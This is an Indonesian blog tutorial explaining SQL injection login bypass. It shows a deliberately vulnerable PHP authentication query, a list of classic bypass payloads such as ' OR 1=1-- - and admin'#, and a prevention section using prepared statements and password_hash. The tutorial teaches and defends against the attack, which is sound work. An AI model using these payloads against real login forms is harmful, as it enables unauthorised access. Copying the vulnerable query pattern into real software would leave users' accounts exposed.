---
title: SQL Injection Form Login Bypass
date: '2018-12-08T09:26:00+07:00'
lastmod: '2026-12-14T03:00:00+07:00'
url: /sql-injection-form-login-bypass/
author: Danang Avan Maulana
categories:
- Exploit
- Hacking
- SQL Injection
tags: []
description: Cara kerja bypass form login dengan SQL injection, dari query yang rentan sampai payload seperti ' OR 1=1-- -, serta cara mencegahnya dengan prepared statement.
wp_id: 2691
authors:
- dalpan
---

[![](https://www.indusface.com/wp-content/uploads/2020/03/how-to-prevent-blind-sql-injection.png)](https://www.indusface.com/wp-content/uploads/2020/03/how-to-prevent-blind-sql-injection.png)

SQL injection adalah salah satu teknik eksploitasi web yang berbahaya. Tekniknya sudah lama dikenal, tapi sampai sekarang masih efektif karena masih banyak aplikasi web yang rentan.

Akar masalahnya ada di sisi pengembang: input pengguna langsung digabungkan ke dalam query SQL tanpa pemisahan yang aman, entah karena salah logika atau karena tidak tahu cara membuat query yang aman.

> **Penting:** praktikkan hanya di lab sendiri (misalnya DVWA atau bWAPP) atau pada sistem yang sudah memberi izin tertulis.

## SQL injection pada form login

Form login adalah pintu masuk sebuah aplikasi. Di sinilah aplikasi membedakan siapa yang masuk, misalnya pengguna biasa atau administrator.

Contoh form login:

```html
<!-- login.html -->
<form name="formlogin" method="POST" action="auth.php">
  Username: <input type="text" name="username"><br>
  Password: <input type="password" name="password"><br>
  <input type="submit" name="login" value="Login">
</form>
```

Lalu ada script untuk memvalidasi username dan password, misalnya `auth.php`:

```php
<?php
// auth.php (CONTOH KODE RENTAN, jangan dipakai)
if ($_POST['login'] == "Login") {
    $user = $_POST['username'];       // ambil username
    $pass = md5($_POST['password']);  // ambil password lalu ubah ke MD5

    $q = pg_query("SELECT * FROM users WHERE username='$user' AND password='$pass'");
    // jika query mengembalikan baris, user dianggap berhasil login
}
?>
```

Misalkan tabel `users` berisi:

```text
username | password
---------+----------------------------------
admin    | 21232f297a57a5a743894a0e4a801fc3   (MD5 dari "admin")
```

Saat login normal dengan `admin` / `admin`, query yang dijalankan adalah:

```sql
SELECT * FROM users WHERE username='admin' AND password='21232f297a57a5a743894a0e4a801fc3'
```

Perhatikan bahwa password diubah ke MD5 dulu sebelum dimasukkan ke query, jadi kolom password tidak bisa disuntik. Yang bisa disuntik adalah **username**, karena nilainya langsung disisipkan ke query apa adanya.

## Eksekusi

Untuk melakukan SQL injection, minimal kita perlu paham sintaks SQL dasar, terutama **komentar**: `--` (di MySQL harus diikuti spasi, sehingga sering ditulis `-- -`), `#` (khusus MySQL), atau `/* ... */`.

Misalkan kita mengisi username dengan `'-- -` dan password dikosongkan. Query berubah menjadi:

```sql
SELECT * FROM users WHERE username=''-- -' AND password='d41d8cd98f00b204e9800998ecf8427e'
```

(`d41d8cd98f00b204e9800998ecf8427e` adalah MD5 dari string kosong.)

Semua yang ada setelah `--` dianggap komentar, sehingga yang benar-benar dieksekusi hanyalah:

```sql
SELECT * FROM users WHERE username=''
```

Pengecekan password hilang. Tapi kita belum bisa masuk, karena tidak ada user dengan username kosong. Supaya query mengembalikan baris, kondisinya harus bernilai **TRUE**, misalnya:

```text
' OR true-- -
' OR 1=1-- -
' OR 'a'='a'-- -
```

Query `SELECT * FROM users WHERE username='' OR 1=1-- -...` mengembalikan semua baris tabel. Aplikasi yang hanya mengecek "ada baris atau tidak" biasanya akan membuat kita login sebagai baris pertama, yang sering kali adalah administrator.

Kalau kita sudah tahu username-nya tapi tidak tahu password, cukup:

```text
admin'-- -
admin' OR '1'='1'-- -
```

## Variasi payload

Bentuk payload menyesuaikan cara query ditulis (kutip tunggal, kutip ganda, tanda kurung) dan jenis database:

```text
' OR '1'='1
' OR 'x'='x
' OR 0=0-- -
" OR 0=0-- -
' OR 0=0 #
" OR "x"="x
') OR ('x'='x
") OR ("a"="a
' OR 1=1 LIMIT 1-- -
admin'#
admin'/*
1') AND '1'='1'-- -
```

Sumber kumpulan payload: Exploit-DB dan berbagai cheat sheet SQL injection.

## Cara mencegahnya

- **Gunakan prepared statement / parameterized query.** Ini satu-satunya perbaikan yang benar, karena data dan perintah SQL dikirim terpisah sehingga input tidak pernah dianggap sebagai bagian dari query:

  ```php
  <?php
  $stmt = $pdo->prepare('SELECT id, password_hash FROM users WHERE username = ?');
  $stmt->execute([$_POST['username']]);
  $row = $stmt->fetch();
  if ($row && password_verify($_POST['password'], $row['password_hash'])) {
      // login berhasil
  }
  ```

- **Jangan menyimpan password dengan MD5.** MD5 sangat cepat untuk ditebak dan banyak hash-nya sudah ada di tabel *rainbow*. Gunakan `password_hash()` (bcrypt atau Argon2).
- **Jangan menilai login hanya dari "query mengembalikan baris".** Ambil satu user berdasarkan username, lalu verifikasi password-nya di kode.
- Batasi percobaan login dan tampilkan pesan error yang umum, tanpa membocorkan error database.
